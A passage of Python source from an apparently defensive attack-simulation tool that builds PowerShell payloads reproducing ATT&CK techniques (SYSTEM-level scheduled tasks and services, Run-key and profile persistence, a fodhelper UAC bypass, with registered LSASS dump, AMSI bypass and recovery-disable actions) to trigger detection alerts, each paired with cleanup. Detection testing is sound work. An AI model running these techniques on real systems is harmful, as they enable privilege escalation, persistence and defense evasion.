                      f"({str(out.get('exec_error'))[:80]}) — counted as an attempt")
    if out.get("run_marker_exists"):
        return True, ("detached AMSI wrapper ran; the child was terminated before it "
                      "could report — counted as a blocked attempt")
    if out.get("agent_terminated"):
        return True, ("detached AMSI task launched and was terminated by the agent "
                      "(0xC0400005) before it could report — counted as a blocked attempt")
    if out.get("create_rc") not in (0, None):
        return False, (f"could not create the detached AMSI task "
                       f"(create_rc={out.get('create_rc')})")
    if out.get("run_rc") not in (0, None):
        return False, (f"could not start the detached AMSI task "
                       f"(run_rc={out.get('run_rc')})")
    return False, ("AMSI task was created but produced no evidence it ran "
                   f"(last_result={out.get('task_last_result')})")


def _lolbin_elevated_powershell_execute(params):
    # Reproduce the tenant's "LOLBIN process executed with a high integrity level"
    # (XDR Agent, T1548): a benign, never-before-seen powershell.exe run at SYSTEM
    # integrity with an uncommon command line. The user's real sighting was an
    # interactive "Run as administrator" PowerShell (RuntimeBroker.exe -> powershell.exe,
    # High integrity). We can't make RuntimeBroker the parent non-interactively over
    # WinRM (session 0, no shell activation), and the detection keys on the LOLBIN's
    # own integrity + uncommon command line, not on the broker. So we launch
    # powershell.exe directly from a one-shot SYSTEM/HIGHEST scheduled task (the same
    # elevation mechanism sc_service_exec uses to trip this alert with cmd.exe) with a
    # unique, harmless command line that only writes a marker. Task, script and marker
    # are all removed afterwards.
    tag = params["tag"]
    task = f"LogSim-{tag}-ElevPS"
    script = _p(tag, "elevps.ps1")
    marker = _p(tag, "elevps.marker")
    # The script is deliberately trivial and non-destructive: write one marker line.
    # Its path is unique per run, so the resulting powershell command line is
    # "uncommon" / unseen on the host (the training-period condition). No spaces in
    # DROP_DIR, so the /tr command line needs no embedded quoting.
    ps_body = (
        "$ErrorActionPreference='Continue'\n"
        "Set-Content -Path '__MARKER__' -Value ('elevps-" + tag + "-' + "
        "[Security.Principal.WindowsIdentity]::GetCurrent().Name) -Encoding ASCII\n"
    ).replace("__MARKER__", marker)
    return (
        _h() +
        "$task = " + _q(task) + "\n"
        "$script = " + _q(script) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'lolbin_elevated_powershell'; task = $task; script = $script }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $script) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $script -Value " + _q(ps_body) + " -Encoding ASCII\n"
        # powershell.exe run DIRECTLY as the task action (not wrapped in cmd), so the
        # LOLBIN process the agent sees is powershell.exe at SYSTEM integrity.
        "$tr = 'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File ' + $script\n"
        "$r.command_line = $tr\n"
        "& schtasks.exe /delete /tn $task /f 2>&1 | Out-Null\n"
        "$create = & schtasks.exe /create /tn $task /tr $tr /sc once /st 23:59 "
        "/ru SYSTEM /rl HIGHEST /f 2>&1 | Out-String\n"
        "$r.create_rc = $LASTEXITCODE\n"
        "if ($r.create_rc -eq 0) {\n"
        "  & schtasks.exe /run /tn $task 2>&1 | Out-Null\n"
        "  $r.run_rc = $LASTEXITCODE\n"
        "  $deadline = (Get-Date).AddSeconds(12)\n"
        "  while (-not (Test-Path $marker) -and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 500 }\n"
        "} else { $r.exec_error = ($create.Trim()) }\n"
        "Start-Sleep -Seconds 1\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) {\n"
        "  $r.ran_as = (Get-Content -Path $marker -Raw).Trim()\n"
        "  $r.result = 'SYSTEM scheduled task launched powershell.exe (high integrity) with an uncommon command line'\n"
        "}\n"
        "& schtasks.exe /delete /tn $task /f 2>&1 | Out-Null\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _lolbin_elevated_powershell_cleanup(params):
    tag = params["tag"]
    task = f"LogSim-{tag}-ElevPS"
    files = ",".join(_q(f) for f in (_p(tag, "elevps.ps1"), _p(tag, "elevps.marker")))
    return (
        "& schtasks.exe /delete /tn " + _q(task) + " /f 2>&1 | Out-Null\n"
        "foreach ($p in @(" + files + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _lolbin_svc_powershell_execute(params):
    # services.exe-parent variant of lolbin_elevated_powershell: a LocalSystem
    # service whose binPath IS powershell.exe (not cmd.exe wrapping it, as
    # sc_service_exec does). The service control manager (services.exe) launches
    # powershell.exe at SYSTEM integrity with an uncommon command line, then the
    # "service" fails to check in (it is not a real service) — the process still ran,
    # which is the detection. Mirrors sc_service_exec's create/start/timeout handling.
    tag = params["tag"]
    svc = f"logsim-{tag}-pssvc"
    script = _p(tag, "svcps.ps1")
    marker = _p(tag, "svcps.marker")
    ps_body = (
        "$ErrorActionPreference='Continue'\n"
        "Set-Content -Path '__MARKER__' -Value ('svcps-" + tag + "-' + "
        "[Security.Principal.WindowsIdentity]::GetCurrent().Name) -Encoding ASCII\n"
    ).replace("__MARKER__", marker)
    return (
        _h() +
        "$svc = " + _q(svc) + "\n"
        "$script = " + _q(script) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'lolbin_svc_powershell'; service = $svc; script = $script }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $script) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $script -Value " + _q(ps_body) + " -Encoding ASCII\n"
        # Every path is space-free, so the binPath stores unquoted. powershell.exe is
        # the service's own image, so services.exe is the direct parent.
        "$bin = 'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File ' + $script\n"
        "$r.command_line = $bin\n"
        "& sc.exe delete $svc 2>&1 | Out-Null\n"
        "try {\n"
        "  $argLine = 'create ' + $svc + ' binPath= \"' + $bin + '\" start= demand obj= LocalSystem'\n"
        "  $cp = Start-Process -FilePath 'sc.exe' -ArgumentList $argLine -PassThru "
        "-WindowStyle Hidden -Wait -ErrorAction Stop\n"
        "  $r.create_rc = $cp.ExitCode\n"
        "} catch { $r.create_rc = -1; $r.exec_error = $_.Exception.Message }\n"
        "$r.created = ((& sc.exe query $svc 2>&1 | Out-String) -notmatch 'FAILED 1060')\n"
        "if ($r.created) {\n"
        "  try {\n"
        "    $p = Start-Process -FilePath 'sc.exe' -ArgumentList 'start',$svc "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "    $deadline = (Get-Date).AddSeconds(12)\n"
        "    while (-not $p.HasExited -and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 400 }\n"
        "    if (-not $p.HasExited) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue }\n"
        "    else { $r.start_rc = $p.ExitCode }\n"
        "  } catch { $r.start_error = $_.Exception.Message }\n"
        "  $deadline2 = (Get-Date).AddSeconds(8)\n"
        "  while (-not (Test-Path $marker) -and (Get-Date) -lt $deadline2) { Start-Sleep -Milliseconds 400 }\n"
        "}\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.ran_as = (Get-Content -Path $marker -Raw).Trim() }\n"
        "& sc.exe stop $svc 2>&1 | Out-Null\n"
        "& sc.exe delete $svc 2>&1 | Out-Null\n"
        "Start-Sleep -Seconds 1\n"
        "$r.deleted = ((& sc.exe query $svc 2>&1 | Out-String) -match 'FAILED 1060')\n"
        "if ($r.marker_created) { $r.result = 'services.exe launched powershell.exe (SYSTEM) with an uncommon command line' }\n"
        "elseif ($r.created) { $r.result = 'service created; powershell ran but did not write the marker in time' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _lolbin_svc_powershell_cleanup(params):
    tag = params["tag"]
    svc = f"logsim-{tag}-pssvc"
    files = ",".join(_q(f) for f in (_p(tag, "svcps.ps1"), _p(tag, "svcps.marker")))
    return (
        "& sc.exe stop " + _q(svc) + " 2>&1 | Out-Null\n"
        "& sc.exe delete " + _q(svc) + " 2>&1 | Out-Null\n"
        "foreach ($p in @(" + files + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


# ── Registration ──────────────────────────────────────────────────────────────

ACTIVITY_PAYLOADS.update({
    # Tranche 2 -- detection-class coverage
    "wmic_process_create": {
        "description": "wmic process call create runs a batch child (T1047)",
        "execute": _wmic_process_create_execute, "cleanup": _wmic_process_create_cleanup,
        "judge": _judge("WMIC process create"), "needs": ("tag",)},
    "schtasks_persist": {
        "description": "schtasks /create onlogon as SYSTEM with a batch action, then /run (T1053.005)",
        "execute": _schtasks_persist_execute, "cleanup": _schtasks_persist_cleanup,
        "judge": _judge("scheduled task"), "needs": ("tag",)},
    "local_account_add": {
        "description": "net user /add a local account and add it to Administrators (T1136.001)",
        "execute": _local_account_add_execute, "cleanup": _local_account_add_cleanup,
        "judge": _judge("local account creation"), "needs": ("tag",)},
    "mavinject_inject": {
        "description": "Mavinject.exe <pid> /INJECTRUNNING version.dll into notepad (T1218.013)",
        "execute": _mavinject_inject_execute, "cleanup": _mavinject_cleanup,
        "judge": _judge("Mavinject injection"), "needs": ("tag",)},
    "installutil_proxy": {
        "description": "csc builds a RunInstaller class, InstallUtil executes its Install method (T1218.004)",
        "execute": _installutil_proxy_execute, "cleanup": _installutil_cleanup,
        "judge": _judge("InstallUtil proxy execution"), "needs": ("tag",)},
    "regasm_proxy": {
        "description": "csc builds a COM-visible assembly, RegAsm invokes its ComRegisterFunction (T1218.009)",
        "execute": _regasm_proxy_execute, "cleanup": _regasm_cleanup,
        "judge": _judge("RegAsm proxy execution"), "needs": ("tag",)},
    "silent_process_exit": {
        "description": "IFEO SilentProcessExit MonitorProcess + GlobalFlag 0x200 on notepad (T1546.012)",
        "execute": _silent_process_exit_execute, "cleanup": _silent_process_exit_cleanup,
        "judge": _judge("SilentProcessExit monitor"), "needs": ("tag",)},
    "masquerade_copy": {
        "description": "copy cmd.exe to a suspicious name (svchost.exe) and run it (T1036.005)",
        "execute": _masquerade_copy_execute, "cleanup": _masquerade_cleanup,
        "judge": _judge("masquerading copy"), "needs": ("tag",)},
    "bits_job": {
        "description": "bitsadmin job with a notify command line, then cancelled (T1197)",
        "execute": _bits_job_execute, "cleanup": _bits_cleanup,
        "judge": _judge("BITS job"), "needs": ("tag",)},
    "eicar_drop": {
        "description": "write the inert EICAR test string for the file-reputation engine (T1204.002)",
        "execute": _eicar_drop_execute, "cleanup": _eicar_cleanup,
        "judge": _judge("EICAR drop"), "needs": ("tag",)},
    "certutil_urlcache": {
        "description": "certutil -urlcache -f downloads a benign batch from a loopback "
                       "HTTP server (sha256 verified, local-only; T1105)",
        "execute": _certutil_urlcache_execute, "cleanup": _urlcache_cleanup,
        "judge": _urlcache_judge, "needs": ("tag",)},
    "staged_exec": {
        "description": "verify (sha256) and execute the exact file handed off by an "
                       "earlier chain action, then clean its marker (T1204.002)",
        "execute": _staged_exec_execute, "cleanup": _staged_exec_cleanup,
        "judge": _staged_exec_judge, "needs": ("tag",)},
    "pktmon_capture": {
        "description": "pktmon filter + start --capture for 6 s on TCP/445, then stop (T1040)",
        "execute": _pktmon_capture_execute, "cleanup": _pktmon_cleanup,
        "judge": _judge("pktmon capture"), "needs": ("tag",)},
    "bcdedit_recovery": {
        "description": "bcdedit disables recovery; reverts to the captured original "
                       "setting immediately standalone, or holds until cleanup in a "
                       "chain/sustain request (T1490)",
        "execute": _bcdedit_recovery_execute,
        "cleanup": _bcdedit_recovery_cleanup,
        "judge": _judge("bcdedit recovery disable"), "needs": ("tag",)},
    "backup_service_stop": {
        "description": "disable and stop the Volume Shadow Copy (VSS) service; "
                       "original start mode/running state held until cleanup in a "
                       "chain/sustain request, otherwise immediately restored (T1489)",
        "execute": _backup_service_stop_execute,
        "cleanup": _backup_service_stop_cleanup,
        "judge": _judge("backup service stop (VSS)"), "needs": ("tag",)},
    "auditpol_disable": {
        "description": "auditpol disables Logon auditing; reverts to captured original "
                       "success/failure policy immediately standalone, or holds until "
                       "cleanup in a chain/sustain request (T1562.002)",
        "execute": _auditpol_disable_execute, "cleanup": _auditpol_disable_cleanup,
        "judge": _judge("audit policy disable"), "needs": ("tag",)},

    # Tranche 3 -- staged hacktools
    "psexec_local": {
        "description": "PsExec64 -s \\\\127.0.0.1 runs a child as SYSTEM over the admin share (T1569.002)",
        "execute": _psexec_local_execute, "cleanup": _psexec_cleanup,
        "judge": _tool_judge("PsExec", "PsExec64.exe"), "needs": ("tag",)},
    "nmap_scan": {
        "description": "staged nmap connect-scans localhost 445/3389/5985/47001 (T1046)",
        "execute": _nmap_scan_execute, "cleanup": _nmap_cleanup,
        "judge": _tool_judge("nmap scan", "nmap.exe"), "needs": ("tag",)},
    "archive_collected": {
        "description": "stage host files with 7zr into a password-protected archive (T1560.001)",
        "execute": _archive_collected_execute, "cleanup": _archive_cleanup,
        "judge": _tool_judge("7z archive", "7zr.exe"), "needs": ("tag",)},
    "plink_auth": {
        "description": "staged plink attempts a batch SSH login to localhost (T1021.004)",
        "execute": _plink_auth_execute, "cleanup": _noop_cleanup,
        "judge": _tool_judge("plink SSH attempt", "plink.exe"), "needs": ("tag",)},
    "winpeas_recon": {
        "description": "staged winPEAS runs its systeminfo checks, output deleted in cleanup (T1082)",
        "execute": _winpeas_recon_execute, "cleanup": _winpeas_cleanup,
        "judge": _tool_judge("winPEAS recon", "winPEASx64.exe"), "needs": ("tag",)},

    # Tranche 4 -- credential access / indirect execution
    "esentutl_copy": {
        "description": "esentutl /y /vss copies the live SAM hive through VSS, with a "
                       "scratch ESE fallback (NTDS-dump path, T1003.003)",
        "execute": _esentutl_copy_execute, "cleanup": _esentutl_cleanup,
        "judge": _judge("esentutl /y /vss copy"), "needs": ("tag",)},
    "msdt_diag": {
        "description": "msdt.exe runs a diagnostic package (signed-binary proxy, T1218)",
        "execute": _msdt_diag_execute, "cleanup": _noop_cleanup,
        "judge": _judge("MSDT diagnostic launch"), "needs": ()},
    "pcalua_forfiles": {
        "description": "pcalua.exe -a and forfiles /c both run a cmd child (indirect execution, T1202)",
        "execute": _pcalua_forfiles_execute, "cleanup": _pcalua_forfiles_cleanup,
        "judge": _judge("pcalua/forfiles indirect execution"), "needs": ("tag",)},

    # Tranche 5 -- service execution / signed-binary proxy / logon persistence
    "sc_service_exec": {
        "description": "sc.exe creates and starts a LocalSystem service that runs a "
                       "batch child, then stops and deletes it (T1543.003)",
        "execute": _sc_service_exec_execute, "cleanup": _sc_service_exec_cleanup,
        "judge": _sc_service_exec_judge, "needs": ("tag",)},
    "odbcconf_regsvr": {
        "description": "odbcconf /s /a {REGSVR ...} invokes DllRegisterServer via a "
                       "signed Microsoft binary (T1218.008)",
        "execute": _odbcconf_regsvr_execute, "cleanup": _noop_cleanup,
        "judge": _odbcconf_regsvr_judge, "needs": ()},
    "msiexec_web": {
        "description": "msiexec /q /i <http URL> launches a remote install attempt "
                       "(T1218.007)",
        "execute": _msiexec_web_execute, "cleanup": _noop_cleanup,
        "judge": _msiexec_web_judge, "needs": ("tag",)},
    "winlogon_shell": {
        "description": "Winlogon Shell/Userinit pointed at a marker command, then "
                       "restored from a saved copy (T1547.004)",
        "execute": _winlogon_shell_execute, "cleanup": _winlogon_shell_cleanup,
        "judge": _winlogon_shell_judge, "needs": ("tag",)},

    # Tranche 6 -- LSASS via comsvcs / AMSI bypass
    "comsvcs_minidump": {
        "description": "rundll32 comsvcs.dll,MiniDump dumps LSASS, then deletes the "
                       "dump (T1003.001)",
        "execute": _comsvcs_minidump_execute, "cleanup": _comsvcs_minidump_cleanup,
        "judge": _comsvcs_minidump_judge, "needs": ("tag",)},
    "amsi_bypass": {
        "description": "hands an AmsiUtils.amsiInitFailed patch to a detached SYSTEM "
                       "task so the agent's script-engine bypass analytic fires "
                       "without killing the WinRM session (T1562.001)",
        "execute": _amsi_bypass_execute, "cleanup": _amsi_bypass_cleanup,
        "judge": _amsi_bypass_judge, "needs": ("tag",)},

    # wip_ until a live run confirms "LOLBIN process executed with a high integrity
    # level" fires (never renamed as cleanup -- only on a confirmed alert).
    "lolbin_elevated_powershell": {
        "description": "SYSTEM/HIGHEST scheduled task launches powershell.exe directly "
                       "with a unique benign command line -- a high-integrity LOLBIN "
                       "with an uncommon command line (T1548)",
        "execute": _lolbin_elevated_powershell_execute,
        "cleanup": _lolbin_elevated_powershell_cleanup,
        "judge": _judge("elevated PowerShell (SYSTEM)"), "needs": ("tag",)},
    "lolbin_svc_powershell": {
        "description": "services.exe launches powershell.exe directly as a LocalSystem "
                       "service -- high-integrity LOLBIN, uncommon command line (T1548)",
        "execute": _lolbin_svc_powershell_execute,
        "cleanup": _lolbin_svc_powershell_cleanup,
        "judge": _judge("elevated PowerShell (services.exe)"), "needs": ("tag",)},
})


# ---------------------------------------------------------------------------
# Tranche 7 -- chain-native persistence, trust and privilege-escalation payloads
#
# Each of these is a small, self-contained, benign action designed to compose
# cleanly into one same-root PowerShell chain step: a fixed reviewed script, one
# compact JSON line of output, explicit outcome fields, and an idempotent cleanup
# that removes/reverts everything the action created.
# ---------------------------------------------------------------------------

def _registry_run_key_execute(params):
    tag = params["tag"]
    marker = _p(tag, "runkey.marker")
    value_name = f"LogSim-{tag}-Run"
    cmdline = f"cmd.exe /c echo runkey-{tag} > {marker}"
    run_key = r"HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
    return (
        _h() +
        "$runKey = " + _q(run_key) + "\n"
        "$valueName = " + _q(value_name) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$cmdline = " + _q(cmdline) + "\n"
        "$r = [ordered]@{ technique = 'registry_run_key'; key = $runKey; "
        "value_name = $valueName; marker = $marker }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $marker) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "try {\n"
        "  if (-not (Test-Path $runKey)) { New-Item -Path $runKey -Force | Out-Null }\n"
        "  New-ItemProperty -Path $runKey -Name $valueName -Value $cmdline "
        "-PropertyType String -Force | Out-Null\n"
        "  $r.value_data = Get-ItemPropertyValue -Path $runKey -Name $valueName -ErrorAction Stop\n"
        "  $r.key_set = ($r.value_data -eq $cmdline)\n"
        "} catch { $r.key_set = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.key_set) {\n"
        "  try {\n"
        "    $p = Start-Process -FilePath 'cmd.exe' -ArgumentList '/c', $cmdline "
        "-PassThru -WindowStyle Hidden -Wait -ErrorAction Stop\n"
        "    $r.run_rc = $p.ExitCode\n"
        "  } catch { $r.exec_error = $_.Exception.Message }\n"
        "  Start-Sleep -Milliseconds 500\n"
        "  $r.marker_created = Test-Path $marker\n"
        "  if ($r.marker_created) { $r.result = 'HKCU Run value registered and its benign command executed' }\n"
        "  else { $r.result = 'HKCU Run value registered (marker command did not run)' }\n"
        "}\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _registry_run_key_cleanup(params):
    tag = params["tag"]
    marker = _p(tag, "runkey.marker")
    value_name = f"LogSim-{tag}-Run"
    keys = [r"HKCU:\Software\Microsoft\Windows\CurrentVersion\Run",
            r"HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce"]
    qkeys = ",".join(_q(k) for k in keys)
    return (
        "$valueName = " + _q(value_name) + "\n"
        "$keys = @(" + qkeys + ")\n"
        "foreach ($k in $keys) {\n"
        "  if (Test-Path $k) {\n"
        "    try { Remove-ItemProperty -Path $k -Name $valueName -Force -ErrorAction Stop } catch {}\n"
        "  }\n"
        "}\n"
        "foreach ($p in @(" + _q(marker) + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "$remaining = $false\n"
        "foreach ($k in $keys) {\n"
        "  if (Test-Path $k) {\n"
        "    try { if ($null -ne (Get-ItemPropertyValue -Path $k -Name $valueName -ErrorAction Stop)) "
        "{ $remaining = $true } } catch {}\n"
        "  }\n"
        "}\n"
        "@{ removed = $true; value_present = $remaining } | ConvertTo-Json -Compress\n"
    )


def _powershell_profile_persist_execute(params):
    tag = params["tag"]
    marker = _p(tag, "profile.marker")
    backup = _p(tag, "profile.bak")
    state = _p(tag, "profile.state")
    appended = f"Set-Content -Path '{marker}' -Value 'profile-{tag}' -Encoding ASCII"
    return (
        _h() +
        "$marker = " + _q(marker) + "\n"
        "$backup = " + _q(backup) + "\n"
        "$state = " + _q(state) + "\n"
        "$appendedLine = " + _q(appended) + "\n"
        "$docs = [Environment]::GetFolderPath('MyDocuments')\n"
        "if (-not $docs) { $docs = Join-Path $env:USERPROFILE 'Documents' }\n"
        "$profilePath = Join-Path $docs 'WindowsPowerShell\\profile.ps1'\n"
        "$r = [ordered]@{ technique = 'powershell_profile_persist'; "
        "profile = $profilePath; marker = $marker }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $marker) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$existed = Test-Path $profilePath\n"
        "$profileDir = Split-Path $profilePath\n"
        "$dirExisted = Test-Path $profileDir\n"
        "$r.profile_existed = $existed\n"
        "try {\n"
        "  New-Item -ItemType Directory -Force -Path $profileDir | Out-Null\n"
        "  if ($existed) { Copy-Item -Path $profilePath -Destination $backup -Force }\n"
        "  elseif (Test-Path $backup) { Remove-Item -Force $backup -ErrorAction SilentlyContinue }\n"
        "  $stateValue = $(if ($existed) { 'present' } else { 'absent' })\n"
        "  Set-Content -Path $state -Value @($stateValue, ('dir=' + [int]$dirExisted)) -Encoding ASCII\n"
        "  Add-Content -Path $profilePath -Value $appendedLine -Encoding ASCII\n"
        "  $r.appended = $true\n"
        "} catch { $r.appended = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.appended) {\n"
        "  try {\n"
        "    $p = Start-Process -FilePath 'powershell.exe' -ArgumentList '-NoLogo',"
        "'-NonInteractive','-ExecutionPolicy','Bypass','-Command','exit 0' "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "    $deadline = (Get-Date).AddSeconds(15)\n"
        "    while (-not $p.HasExited -and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 250 }\n"
        "    if (-not $p.HasExited) {\n"
        "      try { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue } catch {}\n"
        "      $r.child_timed_out = $true\n"
        "    } else { $r.child_rc = $p.ExitCode }\n"
        "    $r.child_launched = $true\n"
        "  } catch { $r.child_launched = $false; $r.exec_error = $_.Exception.Message }\n"
        "  Start-Sleep -Milliseconds 500\n"
        "  $r.marker_created = Test-Path $marker\n"
        "}\n"
        "try {\n"
        "  if (Test-Path $backup) {\n"
        "    Copy-Item -Path $backup -Destination $profilePath -Force\n"
        "    $r.profile_restored = $true\n"
        "  } elseif ((Test-Path $state) -and ((Get-Content -Path $state -TotalCount 1).Trim() -eq 'absent')) {\n"
        "    if (Test-Path $profilePath) { Remove-Item -Force $profilePath -ErrorAction SilentlyContinue }\n"
        "    $stateLines = @(Get-Content -Path $state -ErrorAction SilentlyContinue)\n"
        "    if ($stateLines.Count -gt 1 -and $stateLines[1].Trim() -eq 'dir=0') {\n"
        "      $dir = Split-Path $profilePath\n"
        "      if ((Test-Path $dir) -and (@(Get-ChildItem -Path $dir -Force -ErrorAction SilentlyContinue).Count -eq 0)) "
        "{ Remove-Item -Path $dir -Force -ErrorAction SilentlyContinue }\n"
        "    }\n"
        "    $r.profile_restored = $true\n"
        "  } else { $r.profile_restored = $false; $r.restore_unneeded = $true }\n"
        "} catch { $r.profile_restored = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.marker_created) {\n"
        "  $r.result = 'PowerShell profile appended, loaded by child powershell.exe, and restored'\n"
        "} elseif ($r.appended) {\n"
        "  $r.result = 'PowerShell profile appended and restored (child did not write marker)'\n"
        "}\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _powershell_profile_persist_cleanup(params):
    tag = params["tag"]
    marker = _p(tag, "profile.marker")
    backup = _p(tag, "profile.bak")
    state = _p(tag, "profile.state")
    appended = f"Set-Content -Path '{marker}' -Value 'profile-{tag}' -Encoding ASCII"
    return (
        "$marker = " + _q(marker) + "\n"
        "$backup = " + _q(backup) + "\n"
        "$state = " + _q(state) + "\n"
        "$appendedLine = " + _q(appended) + "\n"
        "$docs = [Environment]::GetFolderPath('MyDocuments')\n"
        "if (-not $docs) { $docs = Join-Path $env:USERPROFILE 'Documents' }\n"
        "$profilePath = Join-Path $docs 'WindowsPowerShell\\profile.ps1'\n"
        "$r = [ordered]@{ removed = $true; profile_restored = $false }\n"
        "try {\n"
        "  if (Test-Path $backup) {\n"
        "    Copy-Item -Path $backup -Destination $profilePath -Force\n"
        "    $r.profile_restored = $true\n"
        "  } elseif ((Test-Path $state) -and ((Get-Content -Path $state -TotalCount 1).Trim() -eq 'absent')) {\n"
        "    if (Test-Path $profilePath) { Remove-Item -Force $profilePath -ErrorAction SilentlyContinue }\n"
        "    $stateLines = @(Get-Content -Path $state -ErrorAction SilentlyContinue)\n"
        "    if ($stateLines.Count -gt 1 -and $stateLines[1].Trim() -eq 'dir=0') {\n"
        "      $dir = Split-Path $profilePath\n"
        "      if ((Test-Path $dir) -and (@(Get-ChildItem -Path $dir -Force -ErrorAction SilentlyContinue).Count -eq 0)) "
        "{ Remove-Item -Path $dir -Force -ErrorAction SilentlyContinue }\n"
        "    }\n"
        "    $r.profile_removed = $true\n"
        "    $r.profile_restored = $true\n"
        "  } elseif (Test-Path $profilePath) {\n"
        "    $lines = @(Get-Content -Path $profilePath -ErrorAction SilentlyContinue)\n"
        "    if (@($lines | Where-Object { $_ -eq $appendedLine }).Count -gt 0) {\n"
        "      $kept = @($lines | Where-Object { $_ -ne $appendedLine })\n"
        "      if ($kept.Count -eq 0) { Remove-Item -Force $profilePath -ErrorAction SilentlyContinue }\n"
        "      else { Set-Content -Path $profilePath -Value $kept -Encoding ASCII }\n"
        "      $r.line_removed = $true\n"
        "      $r.profile_restored = $true\n"
        "    }\n"
        "  }\n"
        "} catch { $r.restore_error = $_.Exception.Message }\n"
        "foreach ($p in @($marker, $backup, $state)) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _fodhelper_uac_bypass_execute(params):
    tag = params["tag"]
    marker = _p(tag, "fodhelper.marker")
    base = r"HKCU:\Software\Classes\ms-settings"
    cmd_key = base + r"\Shell\Open\command"
    cmdline = f"C:\\Windows\\System32\\cmd.exe /c echo fodhelper-{tag} > {marker}"
    return (
        _h() +
        "$base = " + _q(base) + "\n"
        "$cmdKey = " + _q(cmd_key) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$cmdline = " + _q(cmdline) + "\n"
        "$tag = " + _q(tag) + "\n"
        "$r = [ordered]@{ technique = 'fodhelper_uac_bypass'; key = $cmdKey; marker = $marker }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $marker) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$pre = Test-Path $base\n"
        "$ours = $false\n"
        "if ($pre) {\n"
        "  try { if ((Get-ItemPropertyValue -Path $cmdKey -Name 'LogSimTag' -ErrorAction Stop) -eq $tag) "
        "{ $ours = $true } } catch {}\n"
        "}\n"
        "if ($pre -and -not $ours) {\n"
        "  $r.skipped_preexisting = $true\n"
        "  $r.exec_error = 'HKCU ms-settings key existed before the payload; not overwritten'\n"
        "} else {\n"
        "  try {\n"
        "    New-Item -Path $cmdKey -Force | Out-Null\n"
        "    Set-Item -Path $cmdKey -Value $cmdline\n"
        "    New-ItemProperty -Path $cmdKey -Name 'DelegateExecute' -Value '' "
        "-PropertyType String -Force | Out-Null\n"
        "    New-ItemProperty -Path $cmdKey -Name 'LogSimTag' -Value $tag "
        "-PropertyType String -Force | Out-Null\n"
        "    $r.key_written = $true\n"
        "  } catch { $r.key_written = $false; $r.exec_error = $_.Exception.Message }\n"
        "  if ($r.key_written) {\n"
        "    try {\n"
        "      Start-Process -FilePath 'fodhelper.exe' -WindowStyle Hidden -ErrorAction Stop | Out-Null\n"
        "      $r.launched = $true\n"
        "    } catch { $r.launched = $false; $r.exec_error = $_.Exception.Message }\n"
        "    $deadline = (Get-Date).AddSeconds(8)\n"
        "    while (-not (Test-Path $marker) -and (Get-Date) -lt $deadline) "
        "{ Start-Sleep -Milliseconds 300 }\n"
        "    $r.marker_created = Test-Path $marker\n"
        "    if ($r.marker_created) { "
        "$r.result = 'fodhelper auto-elevated the HKCU ms-settings command and wrote the marker' }\n"
        "    elseif ($r.launched) { "
        "$r.result = 'fodhelper launched the ms-settings command (marker not seen yet)' }\n"
        "  }\n"
        "}\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _fodhelper_uac_bypass_cleanup(params):
    tag = params["tag"]
    marker = _p(tag, "fodhelper.marker")
    base = r"HKCU:\Software\Classes\ms-settings"
    cmd_key = base + r"\Shell\Open\command"
    cmdline = f"C:\\Windows\\System32\\cmd.exe /c echo fodhelper-{tag} > {marker}"
    return (
        "$base = " + _q(base) + "\n"
        "$cmdKey = " + _q(cmd_key) + "\n"
        "$tag = " + _q(tag) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$cmdline = " + _q(cmdline) + "\n"
        "$ours = $false\n"
        "if (Test-Path $cmdKey) {\n"
        "  try { if ((Get-ItemPropertyValue -Path $cmdKey -Name 'LogSimTag' -ErrorAction Stop) -eq $tag) "
        "{ $ours = $true } } catch {}\n"
        "  if (-not $ours) { try { if ([string](Get-Item -Path $cmdKey).GetValue('') -eq $cmdline) "
